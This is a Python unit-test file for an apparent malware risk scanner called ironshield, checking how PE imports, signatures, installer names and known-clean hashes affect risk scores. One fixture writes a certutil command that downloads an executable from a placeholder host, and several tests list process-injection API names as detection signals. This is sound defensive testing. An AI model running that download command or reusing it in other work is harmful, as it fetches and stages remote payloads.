from __future__ import annotations

import hashlib
import sys
import tempfile
import unittest
import zipfile
from pathlib import Path

from ironshield.cache import ScanCache
from ironshield.scanner import MalwareRiskScanner, ScannerConfig
from ironshield.signature import SignatureInfo

TESTS_DIR = Path(__file__).resolve().parent
if str(TESTS_DIR) not in sys.path:
    sys.path.insert(0, str(TESTS_DIR))

from test_static_analysis import build_pe


class ScoringPolicyTests(unittest.TestCase):
    def test_general_import_capabilities_do_not_warn_by_themselves(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            sample = root / "utility.exe"
            sample.write_bytes(build_pe(imports=["RegCreateKeyExW", "RegSetValueExW", "WinHttpOpen", "WinHttpConnect"]))
            scanner = _scanner(root, _FakeSignatureChecker("Valid", True), suspicious_path_markers=())
            finding = scanner.scan_file(sample)
            self.assertIn("pe_capability_imports", _codes(finding))
            self.assertNotIn("pe_suspicious_imports", _codes(finding))
            self.assertLess(finding.risk_score, 25)

    def test_mixed_injection_and_network_imports_preserve_warning(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            sample = root / "utility.exe"
            sample.write_bytes(build_pe(imports=["OpenProcess", "VirtualAllocEx", "WriteProcessMemory", "CreateRemoteThread", "WinHttpOpen", "WinHttpConnect"]))
            scanner = _scanner(root, _FakeSignatureChecker("Valid", True), suspicious_path_markers=())
            finding = scanner.scan_file(sample)
            self.assertIn("pe_suspicious_imports", _codes(finding))
            self.assertGreaterEqual(finding.risk_score, 25)

    def test_signed_installer_context_only_reasons_drop_below_triage_threshold(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            sample = root / "DiscordInstaller.exe"
            sample.write_bytes(build_pe(section_name=".UPX0", high_entropy=True) + (b"A" * 1024))
            scanner = _scanner(root, _FakeSignatureChecker("Valid", True), pe_overlay_min_size=128, pe_overlay_ratio_threshold=0.1)

            finding = scanner.scan_file(sample)

            self.assertGreaterEqual(finding.raw_score or 0, 25)
            self.assertEqual(finding.risk_score, 24)
            self.assertLess(finding.risk_score, 25)
            self.assertIn("signed_installer_context_cap", {item.code for item in finding.score_adjustments})
            self.assertEqual(finding.signature_status, "Valid")
            self.assertTrue(finding.file_profile.get("installer_like"))

    def test_suspicious_import_cluster_blocks_signed_installer_cap(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            sample = root / "DiscordInstaller.exe"
            imports = ["OpenProcess", "VirtualAllocEx", "WriteProcessMemory", "CreateRemoteThread"]
            sample.write_bytes(build_pe(imports=imports, section_name=".UPX0", high_entropy=True) + (b"A" * 1024))
            scanner = _scanner(root, _FakeSignatureChecker("Valid", True), pe_overlay_min_size=128, pe_overlay_ratio_threshold=0.1)

            finding = scanner.scan_file(sample)

            self.assertIn("pe_suspicious_imports", _codes(finding))
            self.assertEqual(finding.raw_score, finding.risk_score)
            self.assertGreaterEqual(finding.risk_score, 25)
            self.assertEqual(finding.score_adjustments, [])

    def test_exact_known_clean_hash_caps_context_only_score_to_ten(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            sample = root / "TrustedSetup.exe"
            data = build_pe(section_name=".UPX0", high_entropy=True) + (b"A" * 1024)
            sample.write_bytes(data)
            digest = hashlib.sha256(data).hexdigest()
            scanner = MalwareRiskScanner(
                ScannerConfig(
                    use_signature_check=False,
                    known_clean_hashes={digest},
                    cache_enabled=False,
                    pe_overlay_min_size=128,
                    pe_overlay_ratio_threshold=0.1,
                ),
                cache=ScanCache(root / "cache.json"),
            )

            finding = scanner.scan_file(sample)

            self.assertGreaterEqual(finding.raw_score or 0, 25)
            self.assertEqual(finding.risk_score, 10)
            self.assertIn("known_clean_corpus_cap", {item.code for item in finding.score_adjustments})

    def test_invalid_signature_is_never_reduced_by_installer_context(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            sample = root / "DiscordInstaller.exe"
            sample.write_bytes(build_pe(section_name=".UPX0", high_entropy=True) + (b"A" * 1024))
            scanner = _scanner(root, _FakeSignatureChecker("HashMismatch", False), pe_overlay_min_size=128, pe_overlay_ratio_threshold=0.1)

            finding = scanner.scan_file(sample)

            self.assertIn("invalid_signature", _codes(finding))
            self.assertEqual(finding.raw_score, finding.risk_score)
            self.assertGreaterEqual(finding.risk_score, 25)
            self.assertEqual(finding.score_adjustments, [])

    def test_known_clean_archive_with_strong_child_does_not_get_hash_cap(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            archive = root / "bundle.zip"
            with zipfile.ZipFile(archive, "w") as zf:
                zf.writestr("payload.cmd", "certutil -urlcache -split -f https://example.invalid/a.exe a.exe")
            digest = hashlib.sha256(archive.read_bytes()).hexdigest()
            scanner = MalwareRiskScanner(
                ScannerConfig(
                    use_signature_check=False,
                    known_clean_hashes={digest},
                    cache_enabled=False,
                    suspicious_path_markers=(),
                ),
                cache=ScanCache(root / "cache.json"),
            )

            finding = scanner.scan_file(archive)

            self.assertIn("archive_contents", _codes(finding))
            self.assertTrue(finding.children)
            self.assertNotEqual(finding.risk_score, 10)
            self.assertEqual(finding.score_adjustments, [])

    def test_unsigned_executable_context_stays_low_by_itself(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            sample = root / "tool.exe"
            sample.write_bytes(build_pe())
            scanner = _scanner(root, _FakeSignatureChecker("NotSigned", False), suspicious_path_markers=())

            finding = scanner.scan_file(sample)

            self.assertIn("unsigned_file", _codes(finding))
            self.assertLess(finding.risk_score, 25)


class _FakeSignatureChecker:
    def __init__(self, status: str, signed: bool | None, signer: str | None = "CN=Trusted Publisher") -> None:
        self.status = status
        self.signed = signed
        self.signer = signer

    def check(self, path: Path) -> SignatureInfo:
        return SignatureInfo(signed=self.signed, status=self.status, signer=self.signer)


def _scanner(root: Path, signature_checker: _FakeSignatureChecker, **kwargs: object) -> MalwareRiskScanner:
    config = ScannerConfig(use_signature_check=True, cache_enabled=False, **kwargs)
    return MalwareRiskScanner(config, cache=ScanCache(root / "cache.json"), signature_checker=signature_checker)


def _codes(finding) -> set[str]:
    return {reason.code for reason in finding.reasons}


if __name__ == "__main__":
    unittest.main()
